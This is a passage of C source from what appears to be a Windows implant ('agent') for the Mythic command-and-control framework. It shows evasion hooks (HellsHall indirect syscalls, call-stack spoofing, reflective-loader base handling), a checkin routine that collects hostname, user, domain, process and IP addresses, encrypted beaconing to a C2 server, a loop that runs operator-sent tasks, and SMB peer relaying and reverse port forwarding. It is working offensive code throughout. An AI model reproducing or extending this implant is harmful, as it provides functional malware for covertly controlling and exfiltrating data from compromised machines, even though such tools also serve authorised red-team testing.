    bslen = (buf[pos] << 24) | (buf[pos+1] << 16) | (buf[pos+2] << 8) | buf[pos+3];
    pos += 4;
    if (pos + bslen > len) return;
    bcopy = bslen < sizeof(inst->Blob.host)-1 ? bslen : sizeof(inst->Blob.host)-1;
    es_memcpy(inst->Blob.host, (PVOID)(buf + pos), bcopy);
    inst->Blob.host[bcopy] = 0;
    pos += bslen;

    // Container name
    if (pos + 4 > len) return;
    bslen = (buf[pos] << 24) | (buf[pos+1] << 16) | (buf[pos+2] << 8) | buf[pos+3];
    pos += 4;
    if (pos + bslen > len) return;
    bcopy = bslen < sizeof(inst->Blob.container)-1 ? bslen : sizeof(inst->Blob.container)-1;
    es_memcpy(inst->Blob.container, (PVOID)(buf + pos), bcopy);
    inst->Blob.container[bcopy] = 0;
    pos += bslen;

    // Container-scoped SAS query string (leading '?' tolerated at use time)
    if (pos + 4 > len) return;
    bslen = (buf[pos] << 24) | (buf[pos+1] << 16) | (buf[pos+2] << 8) | buf[pos+3];
    pos += 4;
    if (pos + bslen > len) return;
    bcopy = bslen < sizeof(inst->Blob.sas)-1 ? bslen : sizeof(inst->Blob.sas)-1;
    es_memcpy(inst->Blob.sas, (PVOID)(buf + pos), bcopy);
    inst->Blob.sas[bcopy] = 0;
    pos += bslen;
#endif
}

// ─── Agent init ───
VOID agent_init(PINSTANCE inst, HINSTANCE hDll) {
    SALT_RETAIN(inst);   // build-randomisation sink: keeps the per-build salt alive

    // Base describes the mapped agent image: the loader (reflective
    // bootstrap or UDRL) hands us the mapped DLL base in hDll and
    // SizeOfImage comes from the PE headers.
    if (hDll) {
        PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)(PVOID)hDll;
        if (dos->e_magic == 0x5A4D) {
            PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((PBYTE)hDll + dos->e_lfanew);
            inst->Base.Buffer = (PVOID)hDll;
            inst->Base.Length = (ULONG)nt->OptionalHeader.SizeOfImage;
        }
    }

    resolve_apis(inst);
    parse_config(inst, CONFIG_BYTES, sizeof(CONFIG_BYTES));
    DBG(inst, "[ES] Config parsed");

    // P4-B: HellsHall indirect syscalls (x64 only; WOW64 heaven's-gate
    // transition crashes a 32-bit context). v1 agent_init parity: eager
    // init so injection can prefer indirect syscalls from the first task.
#if defined(INCLUDE_EVASION_HELLSHALL) && defined(_WIN64)
    hellshall_init(inst);
    DBG(inst, "[ES] HellsHall initialized");
#endif
#if defined(INCLUDE_EVASION_CALLSTACK_SPOOF) && defined(_WIN64)
    callstack_spoof_init(inst);
#endif

    inst->Running = TRUE;
    inst->Connected = FALSE;
    inst->KvCount = 0;
    inst->DataStoreCount = 0;
    inst->BofOutput = NULL;
    inst->BofOutputLen = 0;
    inst->BofOutputCap = 0;

    // P2P state (P1b): peer registry + pending delegate blobs (v1 agent_main
    // init parity; INSTANCE is zeroed in DllMain but v1 reset these explicitly).
    inst->LinkedPeerCount = 0;
    inst->PendingMsgCount = 0;
    for (int _lp = 0; _lp < ES_MAX_LINKED_PEERS; _lp++) {
        inst->LinkedPeers[_lp].pipe = NULL;
        inst->LinkedPeers[_lp].active = FALSE;
        inst->LinkedPeers[_lp].delegate_checkin_b64 = NULL;
        inst->LinkedPeers[_lp].delegate_checkin_b64_len = 0;
    }

    // Beacon Gate state (compiled to disabled in P1a; fields stay valid)
    inst->bBeaconGateEnabled = BEACON_GATE_ENABLED;
    inst->bBeaconGateMasking = BEACON_GATE_ENABLED;

    // Initialize BEACON_INFO — preserve the allocatedMemory captured by the
    // DLL_BEACON_USER_DATA reason (it arrives BEFORE DLL_PROCESS_ATTACH).
    ALLOCATED_MEMORY savedAm;
    es_memcpy(&savedAm, &inst->BeaconInfo.allocatedMemory, sizeof(ALLOCATED_MEMORY));
    es_memset(&inst->BeaconInfo, 0, sizeof(BEACON_INFO));
    es_memcpy(&inst->BeaconInfo.allocatedMemory, &savedAm, sizeof(ALLOCATED_MEMORY));
    inst->BeaconInfo.version = ES_VERSION;
    inst->BeaconInfo.beacon_ptr = (char*)hDll;
}

// ─── TLV packing (wire layout frozen by wire-contract.md §2.2:
// [type:1][length:4 BE][data]) ───

static DWORD tlv_size(DWORD data_len) {
    return 5 + data_len; // type(1) + length(4) + data
}

static void tlv_pack(BYTE* buf, BYTE type, const BYTE* data, DWORD data_len) {
    buf[0] = type;
    buf[1] = (data_len >> 24) & 0xFF;
    buf[2] = (data_len >> 16) & 0xFF;
    buf[3] = (data_len >> 8)  & 0xFF;
    buf[4] = data_len & 0xFF;
    if (data && data_len > 0)
        es_memcpy(buf + 5, (PVOID)data, data_len);
}

static void pack_be32(BYTE* out, DWORD val) {
    out[0] = (val >> 24) & 0xFF; out[1] = (val >> 16) & 0xFF;
    out[2] = (val >> 8) & 0xFF;  out[3] = val & 0xFF;
}

// Wrap a TLV payload with the raw 36-byte UUID prefix that Mythic expects
// when mythic_encrypts = True. Mythic strips this prefix for routing, then
// passes the remainder to the translation container (wire-contract.md §2.4).
BYTE* wrap_with_uuid(PINSTANCE inst, BYTE* payload, DWORD payload_len, DWORD* out_len) {
    DWORD uuid_len = 36;
    DWORD total = uuid_len + payload_len;
    BYTE* buf = (BYTE*)es_malloc(inst, total);
    if (!buf) return NULL;
    es_memcpy(buf, inst->Config.uuid, uuid_len);
    if (payload && payload_len > 0)
        es_memcpy(buf + uuid_len, payload, payload_len);
    *out_len = total;
    return buf;
}

// GetAdaptersInfo-compatible minimal struct set (iphlpapi is loaded at
// runtime; the full IP_ADAPTER_INFO layout is heavier than needed).
typedef struct _ES_IP_ADDR_STR {
    struct _ES_IP_ADDR_STR* Next;
    char IpAddress[16];
    char IpMask[16];
    DWORD Context;
} ES_IP_ADDR_STR;

typedef struct _ES_ADAPTER_INFO {
    struct _ES_ADAPTER_INFO* Next;
    DWORD ComboIndex;
    char AdapterName[260];
    char Description[132];
    UINT AddressLength;
    BYTE Address[8];
    DWORD Index;
    UINT Type;
    UINT DhcpEnabled;
    ES_IP_ADDR_STR* CurrentIpAddress;
    ES_IP_ADDR_STR IpAddressList;
} ES_ADAPTER_INFO;

// ─── Checkin message (wire-contract.md §2.4: UUID + HOST ⇒ checkin JSON;
// USER/PID/IPS/ARCH/DOMAIN/INTEGRITY/OS/PROCNAME/EXT_IP optional fields) ───
BYTE* build_checkin_msg(PINSTANCE inst, DWORD* msg_len) {
    DWORD uuid_len = es_strlen(inst->Config.uuid);

    char hostname[256] = {0};
    DWORD hostname_len = sizeof(hostname);
    if (inst->Win32.GetComputerNameExA)
        inst->Win32.GetComputerNameExA(ComputerNameNetBIOS, hostname, &hostname_len);
    DWORD host_slen = es_strlen(hostname);

    char username[256] = {0};
    DWORD user_slen = 0;
    if (inst->Win32.OpenProcessToken && inst->Win32.GetTokenInformation && inst->Win32.LookupAccountSidA) {
        HANDLE hToken = NULL;
        if (inst->Win32.OpenProcessToken(inst->Win32.GetCurrentProcess(), 0x0008, &hToken)) {
            BYTE token_buf[256] = {0};
            DWORD ret_len = 0;
            if (inst->Win32.GetTokenInformation(hToken, TokenUser, token_buf, sizeof(token_buf), &ret_len)) {
                TOKEN_USER* tu = (TOKEN_USER*)token_buf;
                DWORD name_sz = sizeof(username);
                char _dom[256] = {0};
                DWORD dom_sz = sizeof(_dom);
                SID_NAME_USE snu;
                if (inst->Win32.LookupAccountSidA(NULL, tu->User.Sid, username, &name_sz, _dom, &dom_sz, &snu))
                    user_slen = es_strlen(username);
            }
            inst->Win32.CloseHandle(hToken);
        }
    }

    DWORD pid = inst->Win32.GetCurrentProcessId ? inst->Win32.GetCurrentProcessId() : 0;

    char domain[256] = {0};
    DWORD dom_slen = 0;
    typedef DWORD (WINAPI *fnGetEnvVarA)(LPCSTR, LPSTR, DWORD);
    xstr(_gev, "GetEnvironmentVariableA");
    fnGetEnvVarA pGetEnvVar = (fnGetEnvVarA)inst->Win32.GetProcAddress(
        (HMODULE)inst->Modules.Kernel32, _gev);
    if (pGetEnvVar) {
        xstr(_ud, "USERDOMAIN");
        DWORD r = pGetEnvVar(_ud, domain, sizeof(domain) - 1);
        if (r > 0 && r < sizeof(domain)) dom_slen = r;
    }

    xstr(_arch, "x64");
    DWORD arch_slen = 3;

    xstr(_os, "Windows");
    DWORD os_slen = 7;

    char procname[512] = {0};
    DWORD proc_slen = 0;
    if (inst->Win32.GetModuleFileNameA)
        proc_slen = inst->Win32.GetModuleFileNameA(NULL, procname, sizeof(procname) - 1);

    char ips[512] = {0};
    DWORD ips_slen = 0;
    STK_IPHLPAPI(_iphlp);
    HMODULE hIp = inst->Win32.LoadLibraryA(_iphlp);
    if (hIp) {
        typedef DWORD (WINAPI *fnGetAdaptersInfo)(ES_ADAPTER_INFO*, PULONG);
        xstr(_gai, "GetAdaptersInfo");
        fnGetAdaptersInfo pGAI = (fnGetAdaptersInfo)inst->Win32.GetProcAddress(hIp, _gai);
        if (pGAI) {
            ULONG buf_size = 0;
            pGAI(NULL, &buf_size);
            if (buf_size > 0 && buf_size < 65536) {
                ES_ADAPTER_INFO* ai = (ES_ADAPTER_INFO*)es_malloc(inst, buf_size);
                if (ai && pGAI(ai, &buf_size) == 0) {
                    ES_ADAPTER_INFO* cur = ai;
                    while (cur && ips_slen < sizeof(ips) - 20) {
                        char* ip = cur->IpAddressList.IpAddress;
                        if (ip[0] != '0' || ip[1] != '.') {
                            if (ips_slen > 0) ips[ips_slen++] = ';';
                            int il = es_strlen(ip);
                            es_memcpy(ips + ips_slen, ip, il);
                            ips_slen += il;
                        }
                        cur = cur->Next;
                    }
                }
                if (ai) es_free(inst, ai);
            }
        }
    }

    DWORD integrity = 2;

    DWORD total = tlv_size(uuid_len) + tlv_size(host_slen) + tlv_size(user_slen) + tlv_size(4)
                + tlv_size(dom_slen) + tlv_size(arch_slen) + tlv_size(os_slen)
                + tlv_size(proc_slen) + tlv_size(ips_slen) + tlv_size(4) + tlv_size(0);
    BYTE* buf = (BYTE*)es_malloc(inst, total);
    if (!buf) return NULL;

    DWORD pos = 0;
    BYTE be4[4];

    tlv_pack(buf + pos, TLV_TYPE_UUID, (const BYTE*)inst->Config.uuid, uuid_len);   pos += tlv_size(uuid_len);
    tlv_pack(buf + pos, TLV_TYPE_HOST, (const BYTE*)hostname, host_slen);           pos += tlv_size(host_slen);
    tlv_pack(buf + pos, TLV_TYPE_USER, (const BYTE*)username, user_slen);           pos += tlv_size(user_slen);
    pack_be32(be4, pid);
    tlv_pack(buf + pos, TLV_TYPE_PID, be4, 4);                                      pos += tlv_size(4);
    tlv_pack(buf + pos, TLV_TYPE_DOMAIN, (const BYTE*)domain, dom_slen);            pos += tlv_size(dom_slen);
    tlv_pack(buf + pos, TLV_TYPE_ARCH, (const BYTE*)_arch, arch_slen);              pos += tlv_size(arch_slen);
    tlv_pack(buf + pos, TLV_TYPE_OS_INFO, (const BYTE*)_os, os_slen);               pos += tlv_size(os_slen);
    tlv_pack(buf + pos, TLV_TYPE_PROCNAME, (const BYTE*)procname, proc_slen);       pos += tlv_size(proc_slen);
    tlv_pack(buf + pos, TLV_TYPE_IPS, (const BYTE*)ips, ips_slen);                 pos += tlv_size(ips_slen);
    pack_be32(be4, integrity);
    tlv_pack(buf + pos, TLV_TYPE_INTEGRITY, be4, 4);                               pos += tlv_size(4);
    tlv_pack(buf + pos, TLV_TYPE_EXT_IP, (const BYTE*)"", 0);                       pos += tlv_size(0);

    *msg_len = pos;
    return buf;
}

// ─── get_tasking message (wire-contract.md §2.4: UUID + COMMAND) ───
static BYTE* build_get_tasking_msg(PINSTANCE inst, DWORD* msg_len) {
    DWORD uuid_len = es_strlen(inst->Config.uuid);
    xstr(_act, "get_tasking");
    const char* action = _act;
    DWORD action_len = es_strlen(action);

    // P1b delegate drain: collect all pending ACTION_LINK_ADD/MSG/REMOVE blobs
    // into a single TLV_TYPE_DELEGATES(0x1B) payload, concatenated length-
    // prefixed: [len32 + blob][len32 + blob]... (wire-contract.md §2.5). The
    // translator parses these into Mythic's delegates JSON, which auto-creates
    // the peer callback + edge — no explicit edges field exists on this wire.
    BYTE* del_buf = NULL;
    DWORD del_total = 0;
    if (inst->PendingMsgCount > 0) {
        for (DWORD i = 0; i < inst->PendingMsgCount; i++)
            del_total += 4 + inst->PendingMsgs[i].len;
        del_buf = (BYTE*)es_malloc(inst, del_total);
        if (del_buf) {
            DWORD dp = 0;
            for (DWORD i = 0; i < inst->PendingMsgCount; i++) {
                DWORD l = inst->PendingMsgs[i].len;
                pack_be32(del_buf + dp, l);
                dp += 4;
                es_memcpy(del_buf + dp, inst->PendingMsgs[i].data, l);
                dp += l;
                es_free(inst, inst->PendingMsgs[i].data);
            }
            inst->PendingMsgCount = 0;
            del_total = dp;
        }
    }

    DWORD total = tlv_size(uuid_len) + tlv_size(action_len);
    if (del_buf && del_total > 0) total += tlv_size(del_total);

#ifdef INCLUDE_RPFWD
    // W-D2: poll listeners/conns and drain the upstream relay queue into
    // TLV_TYPE_RPFWD (server_id-keyed entries; Mythic-side rportfwd.py makes
    // the onward connections and streams data back down)
    BYTE* rpf_buf = NULL;
    DWORD rpf_len = 0;
    rpfwd_poll(inst);
    rpf_buf = rpfwd_build_upstream(inst, &rpf_len);
    if (rpf_buf && rpf_len > 0) total += tlv_size(rpf_len);
#endif

    BYTE* buf = (BYTE*)es_malloc(inst, total);
    if (!buf) {
        if (del_buf) es_free(inst, del_buf);
#ifdef INCLUDE_RPFWD
        if (rpf_buf) es_free(inst, rpf_buf);
#endif
        return NULL;
    }

    DWORD pos = 0;
    tlv_pack(buf + pos, TLV_TYPE_UUID, (const BYTE*)inst->Config.uuid, uuid_len);
    pos += tlv_size(uuid_len);
    tlv_pack(buf + pos, TLV_TYPE_COMMAND, (const BYTE*)action, action_len);
    pos += tlv_size(action_len);
    if (del_buf && del_total > 0) {
        tlv_pack(buf + pos, TLV_TYPE_DELEGATES, del_buf, del_total);
        pos += tlv_size(del_total);
        es_free(inst, del_buf);
    }
#ifdef INCLUDE_RPFWD
    if (rpf_buf && rpf_len > 0) {
        tlv_pack(buf + pos, TLV_TYPE_RPFWD, rpf_buf, rpf_len);
        pos += tlv_size(rpf_len);
        es_free(inst, rpf_buf);
    }
#endif

    *msg_len = pos;
    return buf;
}

// Queue a pending action-byte message (LINK_ADD/MSG/REMOVE blob) for the main
// loop to drain into the next get_tasking as TLV_DELEGATES. Called from
// cmd_link/cmd_unlink (extern-declared there — headers are frozen).
void queue_pending_msg(PINSTANCE inst, BYTE* data, DWORD len) {
    if (inst->PendingMsgCount >= ES_MAX_PENDING_MSGS) {
        // Drop oldest if full
        es_free(inst, inst->PendingMsgs[0].data);
        for (DWORD i = 1; i < inst->PendingMsgCount; i++)
            inst->PendingMsgs[i - 1] = inst->PendingMsgs[i];
        inst->PendingMsgCount--;
    }
    inst->PendingMsgs[inst->PendingMsgCount].data = data;
    inst->PendingMsgs[inst->PendingMsgCount].len = len;
    inst->PendingMsgCount++;
}

// ─── post_response message for one task result ───
// (wire-contract.md §2.4: UUID + COMMAND + TASKID + OUTPUT/ERROR;
// ERROR overrides output and maps to status:"error" translator-side)
static BYTE* build_response_msg(PINSTANCE inst, const char* task_id,
                                const BYTE* output, DWORD output_len,
                                BOOL is_error, DWORD* msg_len) {
    DWORD uuid_len = es_strlen(inst->Config.uuid);
    DWORD tid_len = es_strlen(task_id);
    xstr(_act, "post_response");
    const char* action = _act;
    DWORD action_len = es_strlen(action);

    DWORD total = tlv_size(uuid_len) + tlv_size(action_len) + tlv_size(tid_len);
    if (output && output_len > 0) {
        total += tlv_size(output_len);
    }

    BYTE* buf = (BYTE*)es_malloc(inst, total);
    if (!buf) return NULL;

    DWORD pos = 0;
    tlv_pack(buf + pos, TLV_TYPE_UUID, (const BYTE*)inst->Config.uuid, uuid_len);
    pos += tlv_size(uuid_len);
    tlv_pack(buf + pos, TLV_TYPE_COMMAND, (const BYTE*)action, action_len);
    pos += tlv_size(action_len);
    tlv_pack(buf + pos, TLV_TYPE_TASKID, (const BYTE*)task_id, tid_len);
    pos += tlv_size(tid_len);

    if (output && output_len > 0) {
        tlv_pack(buf + pos, is_error ? TLV_TYPE_ERROR : TLV_TYPE_OUTPUT, output, output_len);
        pos += tlv_size(output_len);
    }

    *msg_len = pos;
    return buf;
}

// SMB-only builds have no egress channel; http_post_response lives in W3's
// src/transport/http.cc (HTTP) or src/transport/azure_blob.cc (P4-F blob).
// Stub it so non-egress builds still link.
#if !defined(HTTP_TRANSPORT) && !defined(AZURE_BLOB_TRANSPORT)
static BOOL http_post_response(PINSTANCE inst, BYTE* data, DWORD len,
                               BYTE** resp, DWORD* rlen) {
    (void)inst; (void)data; (void)len;
    if (resp) *resp = NULL;
    if (rlen) *rlen = 0;
    return FALSE;
}
#endif

// ─── Send path: encrypt → UUID-prepend → base64 → POST → decode → strip
// UUID → decrypt. Envelope per wire-contract.md §4: mythic_encrypts gives
// IV(16) | AES-256-CBC(plaintext) | HMAC-SHA256(IV||ct), keyed with the
// build-time AESPSK; the raw 36-byte UUID rides outside the encryption. ───
BOOL send_mythic_msg(PINSTANCE inst, BYTE* payload, DWORD payload_len,
                     BYTE** response, DWORD* resp_len) {
    BYTE* send_data = payload;
    DWORD send_len = payload_len;
    BOOL encrypted = has_encryption_key(inst);

    if (encrypted) {
        BYTE* enc = NULL;
        DWORD enc_len = 0;
        if (!mythic_encrypt(inst, payload, payload_len, &enc, &enc_len)) {
            return FALSE;
        }
        send_data = enc;
        send_len = enc_len;
    }

    DWORD wrapped_len = 0;
    BYTE* wrapped = wrap_with_uuid(inst, send_data, send_len, &wrapped_len);
    if (encrypted) es_free(inst, send_data);
    if (!wrapped) return FALSE;

    DWORD b64_len = 0;
    BYTE* b64_data = base64_encode(inst, wrapped, wrapped_len, &b64_len);
    es_free(inst, wrapped);
    if (!b64_data) return FALSE;

    BYTE* raw_resp = NULL;
    DWORD raw_resp_len = 0;
    BOOL ok = http_post_response(inst, b64_data, b64_len, &raw_resp, &raw_resp_len);
    es_free(inst, b64_data);

    if (!ok || !raw_resp || raw_resp_len == 0) {
        if (raw_resp) es_free(inst, raw_resp);
        return FALSE;
    }

    DWORD decoded_len = 0;
    BYTE* decoded = base64_decode(inst, raw_resp, raw_resp_len, &decoded_len);
    es_free(inst, raw_resp);

    if (!decoded || decoded_len <= 36) {
        if (decoded) es_free(inst, decoded);
        if (response) *response = NULL;
        if (resp_len) *resp_len = 0;
        return decoded != NULL;
    }

    DWORD data_len = decoded_len - 36;
    BYTE* data_ptr = decoded + 36;

    if (encrypted && data_len > 0) {
        BYTE* plain = NULL;
        DWORD plain_len = 0;
        if (!mythic_decrypt(inst, data_ptr, data_len, &plain, &plain_len)) {
            es_free(inst, decoded);
            if (response) *response = NULL;
            if (resp_len) *resp_len = 0;
            return FALSE;
        }
        es_free(inst, decoded);
        if (response) {
            *response = plain;
            if (resp_len) *resp_len = plain_len;
        } else {
            es_free(inst, plain);
        }
    } else if (data_len > 0) {
        if (response) {
            BYTE* result = (BYTE*)es_malloc(inst, data_len);
            if (result) {
                es_memcpy(result, data_ptr, data_len);
                *response = result;
                if (resp_len) *resp_len = data_len;
            }
        }
        es_free(inst, decoded);
    } else {
        if (response) *response = NULL;
        if (resp_len) *resp_len = 0;
        es_free(inst, decoded);
    }

    return TRUE;
}

#ifdef SMB_TRANSPORT
// ─── P2P peer-side tasking processor (blueprint smb-p2p-delegate-flow.md) ───
// When THIS agent is the SMB peer, the parent relays delegate frames over the
// pipe: B1's smb_server_loop strips the DELEGATE_RELAY_MAGIC(0xFF) prefix,
// base64-decodes and strips the 36-byte UUID prefix, mythic_decrypts with OUR
// payload key and hands the plaintext TLVs here. We dispatch through the same
// table the HTTP loop uses and return a plaintext post_response TLV message
// (B1 encrypts it under the link session key and UUID-prepends/base64s it).
//
// BLUEPRINT BUG #4a (uuid adoption): Mythic reassigns the peer's callback UUID
// at delegate-checkin time. The checkin response arrives here as
// COMMAND("checkin") + TASKID(new callback uuid) — the peer MUST adopt it into
// Config.uuid so all future traffic (and the parent's peer table) matches.
VOID es_smb_process_tasking(PINSTANCE inst, const BYTE* msg, DWORD msg_len,
                            BYTE** out_resp, DWORD* out_resp_len) {
    *out_resp = NULL;
    *out_resp_len = 0;
    if (!msg || msg_len == 0) return;

    DWORD cmd_name_len = 0;
    BYTE* cmd_name = tlv_find((BYTE*)msg, msg_len, TLV_TYPE_COMMAND, &cmd_name_len);
    DWORD task_id_len = 0;
    BYTE* task_id = tlv_find((BYTE*)msg, msg_len, TLV_TYPE_TASKID, &task_id_len);
    if (!cmd_name || !task_id) return;
    DWORD task_data_len = 0;
    BYTE* task_data = tlv_find((BYTE*)msg, msg_len, TLV_TYPE_DATA, &task_data_len);

    char cmd_buf[64] = {0};
    if (cmd_name_len < sizeof(cmd_buf))
        es_memcpy(cmd_buf, (PVOID)cmd_name, cmd_name_len);

    char tid_buf[40] = {0};
    if (task_id_len < sizeof(tid_buf))
        es_memcpy(tid_buf, (PVOID)task_id, task_id_len);

    // Delegate checkin response: TASKID carries our newly assigned callback
    // UUID. Adopt it (blueprint bug #4a) and ack with an empty response.
    if (cmd_name_len == 7 &&
        cmd_buf[0]=='c' && cmd_buf[1]=='h' && cmd_buf[2]=='e' && cmd_buf[3]=='c' &&
        cmd_buf[4]=='k' && cmd_buf[5]=='i' && cmd_buf[6]=='n') {
        DWORD cp = 0;
        for (; cp < task_id_len && cp < sizeof(inst->Config.uuid) - 1; cp++)
            inst->Config.uuid[cp] = tid_buf[cp];
        inst->Config.uuid[cp] = 0;
        return;
    }

    BYTE* out_data = NULL;
    DWORD out_len = 0;
    BOOL  out_error = FALSE;

    dispatch_command(inst, cmd_buf, task_data, task_data_len,
                     &out_data, &out_len, &out_error);

    // ALWAYS respond (even an empty ack) so the parent's relay never hangs —
    // B1's relay path still produces an empty Mythic-format reply when the
    // processed response is NULL.
    *out_resp = build_response_msg(inst, tid_buf, out_data, out_len,
                                    out_error, out_resp_len);
    if (out_data) es_free(inst, out_data);
}
#endif // SMB_TRANSPORT

// ─── Main tasking loop ───
VOID agent_main(PINSTANCE inst) {
    inst->Running = TRUE;

    // Register the dispatch table BEFORE any task can arrive (v1 pattern).
    register_commands(inst);

    // P4-A guardrails: pre-flight environment checks before any C2 contact
    // (v1 agent_main parity; guardrails.cc is ungated - each check compiles
    // to nothing unless its INCLUDE_GUARDRAIL_* is on, and the master
    // returns TRUE when nothing is enabled). Any enabled check failing ->
    // silent exit, no network traffic.
    {
        xstr(_gr_tag, "[ES] Guardrails check failed, exiting silently");
        if (!guardrails_check(inst)) {
            DBG(inst, _gr_tag);
            return;
        }
    }
#if defined(HTTP_TRANSPORT) || defined(AZURE_BLOB_TRANSPORT)
    // Initial checkin with retry: 6 attempts, 5s between failures.
    // If all fail, exit silently (no point looping with full sleep interval).
    {
        const int max_checkin_attempts = 6;
        const DWORD checkin_retry_ms = 5000;
        for (int attempt = 0; attempt < max_checkin_attempts; attempt++) {
            if (attempt > 0)
                inst->Win32.Sleep(checkin_retry_ms);

            DWORD checkin_len = 0;
                    BYTE* checkin_msg = build_checkin_msg(inst, &checkin_len);
            if (!checkin_msg) continue;

            BYTE* resp = NULL;
            DWORD resp_len = 0;
            if (send_mythic_msg(inst, checkin_msg, checkin_len, &resp, &resp_len) && resp && resp_len > 0) {
                // Checkin reply: TASKID carries the assigned callback UUID.
                DWORD new_id_len = 0;
                BYTE* new_id = tlv_find(resp, resp_len, TLV_TYPE_TASKID, &new_id_len);
                if (new_id && new_id_len <= 36) {
                    es_memcpy(inst->Config.uuid, new_id, new_id_len);
                    inst->Config.uuid[new_id_len] = 0;
                }
                inst->Connected = TRUE;
                DBG(inst, "[ES] Checkin OK");
            }
            if (resp) es_free(inst, resp);
            es_free(inst, checkin_msg);
            if (inst->Connected) break;
        }

        // All attempts exhausted — exit silently.
        if (!inst->Connected) {
            DBG(inst, "[ES] Checkin failed after retries, exiting");
            if (inst->ExitFunc == 1)
                inst->Win32.ExitProcess(0);
            else
                inst->Win32.ExitThread(0);
            return; // unreachable, but satisfies control flow
        }
    }

    while (inst->Running) {
        // Kill-date enforcement: compare current date (YYYYMMDD) against
        // config; past the killdate the agent stops — no further C2 traffic.
        if (inst->Config.killdate > 0) {
            typedef VOID (WINAPI *fnGetSystemTime)(LPSYSTEMTIME);
            xstr(_gst, "GetSystemTime");
            fnGetSystemTime pGST = (fnGetSystemTime)
                inst->Win32.GetProcAddress((HMODULE)inst->Modules.Kernel32, _gst);
            if (pGST) {
                SYSTEMTIME st;
                es_memset(&st, 0, sizeof(st));
                pGST(&st);
                DWORD today = (DWORD)st.wYear * 10000 + (DWORD)st.wMonth * 100 + (DWORD)st.wDay;
                if (today > inst->Config.killdate) {
                    DBG(inst, "[ES] Kill date reached, stopping agent");
                    break;
                }
            }
        }

        if (!inst->Connected) {
            do_sleep(inst, inst->Config.sleep_ms);
            DWORD checkin_len = 0;
            BYTE* checkin_msg = build_checkin_msg(inst, &checkin_len);
            if (checkin_msg) {
                BYTE* resp = NULL;
                DWORD resp_len = 0;
                if (send_mythic_msg(inst, checkin_msg, checkin_len, &resp, &resp_len) && resp && resp_len > 0) {
                    DWORD new_id_len = 0;
                    BYTE* new_id = tlv_find(resp, resp_len, TLV_TYPE_TASKID, &new_id_len);
                    if (new_id && new_id_len <= 36) {
                        es_memcpy(inst->Config.uuid, new_id, new_id_len);
                        inst->Config.uuid[new_id_len] = 0;
                    }
                    inst->Connected = TRUE;
                }
                if (resp) es_free(inst, resp);
                es_free(inst, checkin_msg);
            }
            continue;
        }

        // Get tasks
        BYTE* tasks = NULL;
        DWORD tasks_len = 0;

        DWORD get_msg_len = 0;
        BYTE* get_msg = build_get_tasking_msg(inst, &get_msg_len);
        if (get_msg) {
            send_mythic_msg(inst, get_msg, get_msg_len, &tasks, &tasks_len);
            es_free(inst, get_msg);
        }

        if (tasks && tasks_len > 0) {
            // Iterate ALL task TLV triples (COMMAND/TASKID/DATA) in the
            // get_tasking reply — Mythic delivers the whole queued batch in
            // one response and every task must be executed or it stays
            // "agent processing" server-side forever.
            DWORD tpos = 0;
            while (tpos + 5 <= tasks_len) {
                BYTE t = tasks[tpos];
                DWORD len = ((DWORD)tasks[tpos+1] << 24) | ((DWORD)tasks[tpos+2] << 16) |
                            ((DWORD)tasks[tpos+3] << 8)  | tasks[tpos+4];
                tpos += 5;
                if (tpos + len > tasks_len) break;
                if (t != TLV_TYPE_COMMAND) { tpos += len; continue; }

                // task boundary found: parse this triple
                const BYTE* cmd_name = tasks + tpos; DWORD cmd_name_len = len;
                tpos += len;

                const BYTE* task_id = NULL; DWORD task_id_len = 0;
                const BYTE* task_data = NULL; DWORD task_data_len = 0;
                // find the TASKID (next TLV) then optional DATA before the next COMMAND
                DWORD scan = tpos;
                while (scan + 5 <= tasks_len) {
                    BYTE st = tasks[scan];
                    DWORD slen = ((DWORD)tasks[scan+1] << 24) | ((DWORD)tasks[scan+2] << 16) |
                                 ((DWORD)tasks[scan+3] << 8)  | tasks[scan+4];
                    scan += 5;
                    if (scan + slen > tasks_len) break;
                    if (st == TLV_TYPE_TASKID) {
                        task_id = tasks + scan; task_id_len = slen;
                    } else if (st == TLV_TYPE_DATA && task_id) {
                        task_data = tasks + scan; task_data_len = slen;
                    } else if (st == TLV_TYPE_COMMAND) {
                        scan -= 5;  // rewind: the header belongs to the NEXT task
                        break;
                    }
                    scan += slen;
                }

                char cmd_buf[64] = {0};
                if (cmd_name_len < sizeof(cmd_buf))
                    es_memcpy(cmd_buf, (PVOID)cmd_name, cmd_name_len);

                char tid_buf[40] = {0};
                if (task_id && task_id_len < sizeof(tid_buf))
                    es_memcpy(tid_buf, (PVOID)task_id, task_id_len);
                else
                    tid_buf[0] = 0;

                BYTE* out_data = NULL;
                DWORD out_len = 0;
                BOOL  out_error = FALSE;

                dispatch_command(inst, cmd_buf, (BYTE*)task_data, task_data_len,
                                 &out_data, &out_len, &out_error);

                DWORD resp_msg_len = 0;
                BYTE* resp_msg = build_response_msg(inst, tid_buf, out_data, out_len,
                                                    out_error, &resp_msg_len);
                if (resp_msg) {
                    send_mythic_msg(inst, resp_msg, resp_msg_len, NULL, NULL);
                    es_free(inst, resp_msg);
                }
                if (out_data) es_free(inst, out_data);

                // skip to the next COMMAND TLV
                tpos = scan;
            }

            // ── P1b delegate relay (blueprint smb-p2p-delegate-flow.md) ──
            // The translator packs Mythic's tasking delegates as a
            // TLV_DELEGATES payload containing ACTION_LINK_MSG(0x06) +
            // [len32+uuid | len32+base64-msg] pairs — tasking destined for
            // linked peers. Relay each over the peer's pipe and queue the
            // (decrypted) reply as an ACTION_LINK_MSG blob for the next
            // get_tasking drain. Gated on INCLUDE_CMD_LINK (not SMB_TRANSPORT): the
            // relay uses only the always-compiled client half (smb_send_frame) +
            // LinkedPeers, so any agent that can link can relay - an HTTP-only
            // parent with the link command must still relay peer tasking.
            #if defined(SMB_TRANSPORT) || defined(INCLUDE_CMD_LINK)
                        {
                DWORD del_blob_len = 0;
                BYTE* del_blob = tlv_find(tasks, tasks_len, TLV_TYPE_DELEGATES, &del_blob_len);
                if (del_blob && del_blob_len > 1 && del_blob[0] == LINK_MSG) {
                    DWORD dpos = 1;  // skip action byte
                    while (dpos + 4 < del_blob_len) {
                        // Parse peer UUID (length-prefixed string)
                        DWORD uuid_len = ((DWORD)del_blob[dpos] << 24) | ((DWORD)del_blob[dpos+1] << 16) |
                                         ((DWORD)del_blob[dpos+2] << 8)  | del_blob[dpos+3];
                        dpos += 4;
                        if (dpos + uuid_len + 4 > del_blob_len) break;
                        const char* peer_uuid = (const char*)(del_blob + dpos);
                        dpos += uuid_len;

                        // Parse message blob (length-prefixed bytes)
